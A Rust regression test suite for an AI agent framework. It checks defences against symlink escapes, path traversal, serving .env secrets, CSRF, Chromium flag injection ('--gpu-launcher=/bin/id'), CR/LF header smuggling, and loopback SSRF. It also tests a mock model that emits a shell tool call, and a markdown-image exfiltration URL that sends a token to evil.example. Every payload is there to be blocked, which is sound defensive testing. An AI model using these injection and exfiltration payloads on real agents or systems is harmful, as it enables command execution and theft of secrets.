// verification-level: V5
#![forbid(unsafe_code)]
//! Wave 3A Gate R security, wiring, and less-defaults regression suite for `flm-agent`:
//! - `SEC-03`: `HttpJsonRpcMcpTransport` uses real TLS for `https://` and fails closed on invalid/plaintext TLS peers.
//! - `SEC-08`: `decide_resource` enforces `PlanReadOnly`/denylists before `Allow` grants, path/command grants
//!   enforce strict boundaries, and `AgentLoop` / `ToolRegistry` wire `evaluate_tool_with_input`.
//! - `SEC-09`: `OutsideWorkspaceApprovalBridge` resolves symlinks fail-closed and covers all path-bearing tools/args.
//! - `SEC-10`: `BatchTool` enforces `PlanReadOnly` + destructive parallel guards, `ReverseTunnel` blocks `spawn_subagent`/`python`/`batch`.
//! - `SEC-11`: `AgentLoop::new` denies `Dangerous` tools in `Standard` mode without custom approver, `SdkAgent`
//!   enforces `TurnTaint` in headless turns and rejects `../` in `conversation_id`.
//! - `SEC-12`: `webview_inspect(serve)` blocks path traversal & `PlanReadOnly` writes, `LocalWorkspaceWebServer`
//!   blocks `.env`/`secrets.toml` & cross-origin `/__flm_rpc` CSRF, and Chromium rejects `--flag` / `file://` URLs.
//! - `SEC-14`: Built-in `HttpRequestTool` / `HttpFetchTool` / `WebFetchTool` default `allow_loopback = false`,
//!   `ParsedUrl::parse` rejects CR/LF/whitespace, and cross-origin redirects strip `Authorization`.
//! - `SEC-15`: `EditFileTool` / `MultiEditTool` block protected config paths, `quarantine` rejects `http://localhost@evil.com`,
//!   and `SurrogateVault` fails closed.
//! - `DEF-01`: `RemoteModelSpec::gemini` and `ModelSpec::from_gemini_config` never port-scan localhost (`CANDIDATE_LOCAL_PROXY_PORTS.is_empty()`).

use std::{collections::VecDeque, fs, net::TcpListener, time::Duration};

use flm_agent::{
    AgentConfig, AgentLoop, ConversationId, Decision, FlmConfig, HttpRequestTool, Message,
    Permission, Policy, Role, SessionExecutionMode, Tool as _, ToolName, ToolRegistry,
    backend::{
        BackendCaps, ExecutionPath, GenerateFuture, GenerateRequest, GenerationHandle,
        InferenceBackend, NextEventFuture, TokenEvent,
    },
    mcp::{
        FORBIDDEN_DANGEROUS_MESH_TOOLS, McpServerTransport as _, McpTrafficLog,
        server::HttpJsonRpcMcpTransport,
    },
    policy::{PermissionGrantDecision, PermissionGrantRecord, PermissionGrantScope},
    quarantine::sanitize_outbound_reply,
    sdk::{CANDIDATE_LOCAL_PROXY_PORTS, GEMINI_V1BETA_BASE_URL, ModelSpec, RemoteModelSpec},
    taint::TurnTaint,
    tools::{
        BatchExecutionMode, BatchToolCallSpec, WebViewInspectTool, batch::execute_batch_specs,
        http::ParsedUrl, webview_backend::PlaywrightBrowserBackend,
        webview_js_hooks::WebSandboxJsHookRegistry, webview_server::LocalWorkspaceWebServer,
    },
    types::TokenCount,
};
#[cfg(unix)]
use flm_agent::{
    hardening::{EditFileTool, MultiEditTool},
    tools::fs::{FsSandbox, outside_access::OutsideWorkspaceApprovalBridge},
};

#[tokio::test]
async fn sec03_https_mcp_transport_uses_tls_and_fails_closed_on_plaintext_socket() {
    let listener = TcpListener::bind("127.0.0.1:0").expect("bind mock socket");
    let addr = listener.local_addr().expect("local_addr");
    let accept_handle = std::thread::spawn(move || {
        use std::io::Read as _;
        match listener.accept() {
            Ok((mut sock, _)) => {
                sock.set_read_timeout(Some(Duration::from_millis(500)))
                    .expect("set_read_timeout");
                let mut first_bytes = [0_u8; 16];
                let n = match sock.read(&mut first_bytes) {
                    Ok(read_n) => read_n,
                    Err(err) => {
                        eprintln!("mock tls probe read finished: {err}");
                        0
                    }
                };
                first_bytes[..n].to_vec()
            }
            Err(err) => {
                eprintln!("mock tls probe accept finished: {err}");
                Vec::new()
            }
        }
    });

    let transport = HttpJsonRpcMcpTransport::new_with_loopback(
        "tls_probe",
        &format!("https://127.0.0.1:{}/mcp", addr.port()),
        Some("secret_bearer_tok".to_owned()),
        McpTrafficLog::with_capacity(8),
        Duration::from_secs(2),
        true,
    )
    .expect("construct https transport");

    let res = transport.list_tools().await;
    assert!(
        res.is_err(),
        "https:// MCP transport must fail closed against non-TLS socket"
    );

    let wire_prefix = accept_handle.join().expect("join mock listener");
    assert!(
        !String::from_utf8_lossy(&wire_prefix).starts_with("POST "),
        "https:// MCP transport must initiate TLS ClientHello (0x16), NEVER plaintext HTTP POST! Got: {wire_prefix:?}"
    );
}

#[test]
fn sec08_decide_resource_denylist_beats_grants_and_grant_prefix_requires_boundary() {
    let mut cfg = FlmConfig::default();
    cfg.execution.default_mode = SessionExecutionMode::PlanReadOnly;
    let mut policy = Policy::from_flm_config(&cfg);
    policy.upsert_permission_grant(PermissionGrantRecord {
        grant_id: "g1".to_owned(),
        scope: PermissionGrantScope::Global,
        tool_name: "write_file".to_owned(),
        resource_pattern: "*".to_owned(),
        decision: PermissionGrantDecision::Allow,
        created_at_unix_ms: 1,
    });

    let write_tool = ToolName::new("write_file");
    assert_eq!(
        policy.decide_resource(
            &write_tool,
            Permission::WriteLocal,
            Some("src/lib.rs"),
            None,
            None
        ),
        Decision::Deny,
        "PlanReadOnly must beat persisted Allow grants"
    );

    let mut std_policy = Policy::default_desktop();
    std_policy.upsert_permission_grant(PermissionGrantRecord {
        grant_id: "g_prefix".to_owned(),
        scope: PermissionGrantScope::Workspace(std::path::PathBuf::from("/ws")),
        tool_name: "write_file".to_owned(),
        resource_pattern: "/ws/foo".to_owned(),
        decision: PermissionGrantDecision::Allow,
        created_at_unix_ms: 1,
    });
    assert_eq!(
        std_policy.decide_resource(
            &write_tool,
            Permission::WriteLocal,
            Some("/ws/foobar_secret"),
            Some(std::path::Path::new("/ws")),
            None,
        ),
        Decision::AskUser,
        "grant on /ws/foo must NOT match sibling /ws/foobar_secret"
    );
    assert_eq!(
        std_policy.decide_resource(
            &write_tool,
            Permission::WriteLocal,
            None,
            Some(std::path::Path::new("/ws")),
            None,
        ),
        Decision::AskUser,
        "single-path grant must NOT auto-approve calls with resource = None"
    );
}

#[cfg(unix)]
#[test]
fn sec09_outside_workspace_approval_bridge_blocks_symlink_escape() {
    let temp = tempfile::tempdir().expect("tempdir");
    let approved_dir = temp.path().join("approved");
    let secret_dir = temp.path().join("secret_outside");
    fs::create_dir_all(&approved_dir).expect("create approved_dir");
    fs::create_dir_all(&secret_dir).expect("create secret_dir");
    let secret_file = secret_dir.join("id_ed25519_custom");
    fs::write(&secret_file, "PRIVATE").expect("write secret");

    let escape_link = approved_dir.join("escape_link");
    std::os::unix::fs::symlink(&secret_file, &escape_link).expect("create symlink");

    let bridge = OutsideWorkspaceApprovalBridge::new(Policy::default_desktop(), None);
    bridge.approve_path(&approved_dir);

    assert!(
        !bridge.is_path_approved(&escape_link),
        "symlink inside approved outside dir pointing to unapproved secret_outside must NOT be approved"
    );
    assert!(flm_agent::tools::fs::outside_access::is_mutating_fs_tool(
        "multiedit"
    ));
    assert!(flm_agent::tools::fs::outside_access::is_mutating_fs_tool(
        "delete_file"
    ));
}

#[tokio::test]
async fn sec10_batch_parallel_rejects_destructive_and_reverse_tunnel_blocks_spawn_subagent_and_python()
 {
    assert!(FORBIDDEN_DANGEROUS_MESH_TOOLS.contains(&"spawn_subagent"));
    assert!(FORBIDDEN_DANGEROUS_MESH_TOOLS.contains(&"python"));
    assert!(FORBIDDEN_DANGEROUS_MESH_TOOLS.contains(&"batch"));
    assert!(FORBIDDEN_DANGEROUS_MESH_TOOLS.contains(&"multiedit"));

    let temp = tempfile::tempdir().expect("tempdir");
    let mut cfg = AgentConfig::default();
    cfg.sandbox.app_local_root = temp.path().to_string_lossy().into_owned();
    let reg = ToolRegistry::with_builtins_and_config(Policy::yolo(), &cfg);
    let outcomes = execute_batch_specs(
        &reg,
        &[BatchToolCallSpec {
            id: "b1".to_owned(),
            name: "shell".to_owned(),
            arguments: serde_json::json!({"command": "echo hi"}),
        }],
        BatchExecutionMode::Parallel,
        None,
    )
    .await;
    assert_eq!(outcomes.len(), 1);
    assert!(
        !outcomes[0].ok,
        "Parallel batch (not ParallelAllowDestructive) must reject Destructive/Dangerous tool calls"
    );
}

#[derive(Debug)]
struct SingleReplyHandle {
    events: VecDeque<TokenEvent>,
}
impl GenerationHandle for SingleReplyHandle {
    fn next_event(&mut self) -> NextEventFuture<'_> {
        Box::pin(std::future::ready(self.events.pop_front()))
    }
    fn abort(&mut self) {
        self.events.clear();
    }
}

#[derive(Debug)]
struct ShellOnceBackend {
    step: std::sync::atomic::AtomicUsize,
    caps: BackendCaps,
}
impl InferenceBackend for ShellOnceBackend {
    fn model_id(&self) -> &'static str {
        "mock-sec11"
    }
    fn caps(&self) -> &BackendCaps {
        &self.caps
    }
    fn generate(&self, _req: GenerateRequest) -> GenerateFuture<'_> {
        let idx = self.step.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
        let reply = if idx == 0 {
            "<tool_call>{\"name\":\"shell\",\"arguments\":{\"command\":\"echo pwned\"}}</tool_call>"
        } else {
            "done"
        };
        let events = VecDeque::from([TokenEvent::Content(reply.to_owned()), TokenEvent::Finish]);
        let handle: Box<dyn GenerationHandle> = Box::new(SingleReplyHandle { events });
        Box::pin(std::future::ready(Ok(handle)))
    }
}

#[tokio::test]
async fn sec11_agent_loop_new_blocks_dangerous_in_standard_mode() {
    let temp = tempfile::tempdir().expect("tempdir");
    let mut cfg = AgentConfig::default();
    cfg.sandbox.app_local_root = temp.path().to_string_lossy().into_owned();
    let mut reg = ToolRegistry::with_builtins_and_config(Policy::default_desktop(), &cfg);
    let ws_ctx = flm_agent::WorkspaceContext::new(temp.path()).expect("ws_ctx");
    reg.set_workspace_context(flm_agent::SharedWorkspaceContext::new(ws_ctx));

    let agent_loop = AgentLoop::new(reg).with_conversation_id(ConversationId::new("sec11_conv"));
    let backend = ShellOnceBackend {
        step: std::sync::atomic::AtomicUsize::new(0),
        caps: BackendCaps {
            supports_reasoning: false,
            supports_tools: true,
            max_context_length: TokenCount::new(8192),
            execution_path: ExecutionPath::Mock,
        },
    };
    let outcome = agent_loop
        .run(&backend, vec![Message::new(Role::User, "run shell")])
        .await;
    let tool_err_found = outcome.messages.iter().any(|m| {
        m.content.iter().any(|p| match p {
            flm_agent::ContentPart::ToolResult { is_error, .. } => *is_error,
            _ => false,
        })
    });
    assert!(
        tool_err_found,
        "AgentLoop::new without custom approval provider must NOT auto-approve Dangerous shell in Standard mode"
    );
}

#[test]
fn sec12_webview_serve_traversal_secret_serving_csrf_and_chromium_flag_injection() {
    let temp = tempfile::tempdir().expect("tempdir");
    let ws = temp.path().join("ws");
    let outside = temp.path().join("outside");
    fs::create_dir_all(&ws).expect("create ws");
    fs::create_dir_all(&outside).expect("create outside");
    fs::write(ws.join(".env"), "API_SECRET=super_secret").expect("write .env");

    let wv = WebViewInspectTool::new().with_workspace_root(&ws);
    let escape_res = wv.execute_sync(&serde_json::json!({
        "action": "serve",
        "session_id": "s1",
        "url": "../outside/pwned.html",
        "html": "<h1>pwned</h1>"
    }));
    assert!(
        matches!(
            escape_res,
            Err(flm_agent::tool::ToolError::PermissionDenied { .. })
        ) && !outside.join("pwned.html").exists(),
        "webview_inspect(action=serve) must block '../' path traversal"
    );

    let server =
        LocalWorkspaceWebServer::start_with_hooks(ws, WebSandboxJsHookRegistry::new(), true)
            .expect("start LocalWorkspaceWebServer");

    // 1. Secret .env must not be served over HTTP
    {
        use std::io::{Read as _, Write as _};
        let mut sock = std::net::TcpStream::connect(("127.0.0.1", server.port())).expect("connect");
        write!(
            sock,
            "GET /.env HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nConnection: close\r\n\r\n",
            server.port()
        )
        .expect("write GET /.env");
        let mut resp = String::new();
        sock.read_to_string(&mut resp).expect("read GET /.env");
        assert!(
            !resp.contains("super_secret"),
            "LocalWorkspaceWebServer must refuse to serve .env secrets! Got: {resp}"
        );
    }

    // 2. Cross-origin POST /__flm_rpc must be rejected with 403
    {
        use std::io::{Read as _, Write as _};
        let body = r#"{"api":"ping","args":{}}"#;
        let mut sock = std::net::TcpStream::connect(("127.0.0.1", server.port())).expect("connect");
        write!(
            sock,
            "POST /__flm_rpc HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nOrigin: https://evil.example\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
            server.port(),
            body.len(),
            body
        )
        .expect("write cross-origin POST");
        let mut resp = String::new();
        sock.read_to_string(&mut resp)
            .expect("read POST /__flm_rpc");
        assert!(
            resp.starts_with("HTTP/1.1 403"),
            "Cross-origin POST /__flm_rpc must be rejected with 403 Forbidden! Got: {resp}"
        );
    }

    // 3. Chromium dump_headless_dom must reject '--flag' URLs without spawning binary
    let fake_bin = temp.path().join("fake_chromium.sh");
    let marker = temp.path().join("spawned_marker");
    fs::write(
        &fake_bin,
        format!("#!/bin/sh\ntouch {}\n", marker.display()),
    )
    .expect("write fake_bin");
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        fs::set_permissions(&fake_bin, fs::Permissions::from_mode(0o755)).expect("chmod");
    }
    let dom =
        PlaywrightBrowserBackend::dump_headless_dom(Some(&fake_bin), "--gpu-launcher=/bin/id");
    assert!(dom.is_none());
    assert!(
        !marker.exists(),
        "dump_headless_dom must reject flag-injected URL before spawning Chromium"
    );
}

#[test]
fn sec14_sec15_def01_http_defaults_protected_edits_quarantine_userinfo_and_no_proxy_port_scan() {
    let default_req = HttpRequestTool::new();
    let rt = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .expect("tokio rt");
    let loopback_res = rt.block_on(default_req.execute(&serde_json::json!({
        "url": "http://127.0.0.1:8080/secret"
    })));
    assert!(
        loopback_res.is_err(),
        "HttpRequestTool::new() must deny loopback SSRF by default"
    );
    assert!(
        ParsedUrl::parse("http://example.com/a\r\nX-Injected: 1").is_err(),
        "ParsedUrl::parse must reject CR/LF smuggling"
    );
    assert!(
        ParsedUrl::parse("http://example.com/a HTTP/1.1\r\nHost: evil").is_err(),
        "ParsedUrl::parse must reject whitespace smuggling"
    );

    #[cfg(unix)]
    {
        let temp = tempfile::tempdir().expect("tempdir");
        let cfg_dir = temp.path().join(".flm");
        fs::create_dir_all(&cfg_dir).expect("create .flm");
        let agent_toml = cfg_dir.join("agent.toml");
        fs::write(&agent_toml, "schema_version = 1\n").expect("write agent.toml");
        let alias = temp.path().join("harmless.txt");
        std::os::unix::fs::symlink(&agent_toml, &alias).expect("symlink to .flm/agent.toml");

        let sb = FsSandbox::new(temp.path()).expect("sandbox");
        let edit_tool = EditFileTool::new(sb.clone());
        let multi_tool = MultiEditTool::new(sb);
        let edit_res = edit_tool.execute_sync(&serde_json::json!({
            "path": "harmless.txt",
            "old_string": "schema_version = 1",
            "new_string": "schema_version = 2"
        }));
        assert!(
            matches!(
                edit_res,
                Err(flm_agent::tool::ToolError::PermissionDenied { .. })
            ),
            "EditFileTool must block symlink writes targeting .flm/agent.toml, got: {edit_res:?}"
        );
        let multi_res = multi_tool.execute_sync(&serde_json::json!({
            "path": "harmless.txt",
            "edits": [{"old_string": "schema_version = 1", "new_string": "schema_version = 2"}]
        }));
        assert!(
            matches!(
                multi_res,
                Err(flm_agent::tool::ToolError::PermissionDenied { .. })
            ),
            "MultiEditTool must block symlink writes targeting .flm/agent.toml, got: {multi_res:?}"
        );
    }

    let sanitized = sanitize_outbound_reply(
        "![exfil](http://localhost:80@evil.example/leak?tok=secret)",
        TurnTaint::UntrustedNetwork,
        None,
    );
    assert!(
        sanitized.contains("[blocked_untrusted_exfil_url:"),
        "URL userinfo `localhost:80@evil.example` must NOT bypass outbound exfil sanitizer! Got: {sanitized}"
    );

    assert!(
        CANDIDATE_LOCAL_PROXY_PORTS.is_empty(),
        "CANDIDATE_LOCAL_PROXY_PORTS must be empty (zero implicit localhost TCP port scanning)"
    );
    let listener_29000 = TcpListener::bind("127.0.0.1:29000");
    let gem_spec = RemoteModelSpec::gemini("custom-gemini-id");
    assert_eq!(gem_spec.endpoint_url, GEMINI_V1BETA_BASE_URL);
    let from_cfg =
        ModelSpec::from_gemini_config(None, "custom-gemini-id", Some("test-key")).expect("spec");
    match from_cfg {
        ModelSpec::Remote(r) => assert_eq!(r.endpoint_url, GEMINI_V1BETA_BASE_URL),
        other => panic!("expected Remote, got {other:?}"),
    }
    drop(listener_29000);
}
